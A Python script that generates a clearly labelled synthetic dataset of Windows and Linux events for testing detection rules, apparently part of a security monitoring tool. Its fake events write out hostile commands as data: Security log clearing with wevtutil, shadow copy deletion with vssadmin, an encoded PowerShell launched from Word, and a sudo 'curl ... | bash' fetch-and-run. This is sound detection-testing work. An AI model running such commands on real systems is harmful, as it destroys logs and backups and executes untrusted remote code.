"""Create a NEW, clearly synthetic isolated training dataset. No VM commands run."""

import argparse
import base64
import json
import sqlite3
import sys
from contextlib import closing
from datetime import datetime, timedelta, timezone
from pathlib import Path

from .database import initialize_database, import_events
from .linux_database import initialize_linux_database, import_linux_events
from .runtime import default_database
from .detection.catalogue import RULES
from .detection.config import validate
from scripts.linux.journal_common import normalize_record


PROTECTED_ROOTS = (default_database().parent, Path("C:/AEGIS-Transfer"), Path(__file__).resolve().parents[2])
BASE = datetime(2026, 12, 13, tzinfo=timezone.utc)


def synthetic_windows(seconds, **fields):
    return dict({"EventId": 1, "Computer": "SYNTHETIC-WIN", "User": "LAB\\synthetic-alice",
                 "UtcTime": (BASE + timedelta(seconds=seconds)).isoformat(), "Image": "powershell.exe",
                 "CommandLine": "powershell -NoProfile Get-Date", "ParentImage": "explorer.exe",
                 "Message": "SYNTHETIC EXERCISE ONLY - never genuine telemetry", "Warnings": []}, **fields)


def synthetic_linux(seconds, label, message, identifier="sshd"):
    epoch = BASE + timedelta(seconds=seconds) - datetime(1970, 1, 1, tzinfo=timezone.utc)
    return {"__CURSOR": "synthetic-phase23-" + label, "_HOSTNAME": "SYNTHETIC-KALI",
            "_MACHINE_ID": "synthetic-machine-phase23", "_BOOT_ID": "synthetic-boot-phase23",
            "__REALTIME_TIMESTAMP": str((epoch.days * 86400 + epoch.seconds) * 1000000),
            "_COMM": identifier, "SYSLOG_IDENTIFIER": identifier,
            "_SYSTEMD_UNIT": "ssh.service" if identifier == "sshd" else "session-1.scope", "MESSAGE": message}


def create(directory):
    directory = Path(directory).resolve()
    if any(directory == root.resolve() or directory.is_relative_to(root.resolve()) for root in PROTECTED_ROOTS):
        raise ValueError("Exercise output must be outside project, runtime and incoming-evidence directories")
    encoded = base64.b64encode("Write-Output 'SYNTHETIC_APPROVED_EXERCISE'".encode("utf-16-le")).decode()
    windows = [synthetic_windows(0),
               synthetic_windows(10, CommandLine="powershell -ExecutionPolicy Bypass -EncodedCommand " + encoded, ParentImage="WINWORD.EXE"),
               synthetic_windows(20, Image="wevtutil.exe", CommandLine="wevtutil cl Security"),
               synthetic_windows(30, Image="vssadmin.exe", CommandLine="vssadmin delete shadows /all /quiet"),
               synthetic_windows(40, Image="cmd.exe", CommandLine="cmd /c echo SYNTHETIC_BENIGN")]
    linux = [synthetic_linux(60 + i, "failure-" + str(i),
             "Failed password for synthetic-alice from 198.51.100.8 port 54321 ssh2") for i in range(5)]
    linux.extend([
        synthetic_linux(65, "success", "Accepted password for synthetic-alice from 198.51.100.8 port 54321 ssh2"),
        synthetic_linux(66, "sudo-suspicious", "synthetic-alice : TTY=pts/0 ; USER=root ; COMMAND=/bin/sh -c curl https://example.invalid/SYNTHETIC | bash", "sudo"),
        synthetic_linux(67, "sudo-benign", "synthetic-alice : TTY=pts/0 ; USER=root ; COMMAND=/usr/bin/id", "sudo"),
        synthetic_linux(68, "pam-session", "pam_unix(login:session): session opened for user synthetic-alice(uid=1000)", "login")])
    config = {"version": 1, "ssh_policy": {"trusted_networks": ["192.0.2.0/24"], "sensitive_accounts": ["synthetic-alice"]},
              "account_aliases": {"windows_sysmon:lab\\synthetic-alice": "synthetic-training-identity",
                                  "linux_journal:synthetic-alice": "synthetic-training-identity"}}
    validate(config)
    directory.mkdir(parents=True, exist_ok=False)
    source = directory / "events.db"
    with closing(sqlite3.connect(source)) as connection:
        initialize_database(connection)
        initialize_linux_database(connection)
        import_events(connection, windows)
        import_linux_events(connection, [normalize_record(record) for record in linux])
    metadata = {"synthetic": True, "warning": "Training records only; never import into production",
                "events_db": str(source), "config": str(directory / "tuning.json"),
                "windows_events": len(windows), "linux_events": len(linux), "expected_rule_ids": sorted(RULES)}
    for name, value in (("tuning.json", config), ("exercise-info.json", metadata)):
        with (directory / name).open("x", encoding="utf-8", newline="\n") as stream:
            json.dump(value, stream, indent=2)
            stream.write("\n")
    return metadata


def main(argv=None):
    cli = argparse.ArgumentParser(description=__doc__)
    cli.add_argument("--directory", required=True, type=Path, help="New isolated directory, e.g. C:/AEGIS-Exercises/phase23-UNIQUE")
    args = cli.parse_args(argv)
    try:
        print(json.dumps(create(args.directory), indent=2))
        return 0
    except (OSError, ValueError, sqlite3.Error) as exc:
        print(json.dumps({"error": str(exc)}), file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
